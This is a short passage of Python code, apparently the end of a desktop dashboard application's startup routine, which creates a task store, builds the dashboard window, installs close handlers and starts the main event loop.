    store = TaskStore()
    dash = Dashboard(root, scope, store, demo=demo)
    _install_close_handlers(dash)
    root.mainloop()
